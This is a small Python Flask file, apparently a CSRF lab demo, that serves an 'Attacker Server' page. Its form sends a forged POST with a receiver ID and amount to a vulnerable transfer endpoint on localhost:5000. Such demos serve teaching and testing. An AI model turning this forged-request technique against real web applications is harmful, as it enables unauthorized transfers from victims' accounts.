from flask import Flask

app = Flask(__name__)


@app.route("/")
def attack():
    return """<!DOCTYPE html>
<html>
<head>
<title>Attacker Server</title>
</head>
<body>

<h3>Attacker Form</h3>
<p>Enter a receiver account ID and amount below. When you submit, the form sends a POST to the vulnerable app on port 5000.</p>

<form id="csrf" action="http://localhost:5000/transfer" method="POST">
    <label>Receiver Account ID:<br>
        <input type="number" name="receiver_id" placeholder="Receiver Account ID" required>
    </label>
    <br><br>
    <label>Amount:<br>
        <input type="number" name="amount" placeholder="Amount" min="1" required>
    </label>
    <br><br>
    <button type="submit">Send Attack</button>
</form>

</body>
</html>"""


if __name__ == "__main__":
    app.run(port=8000)
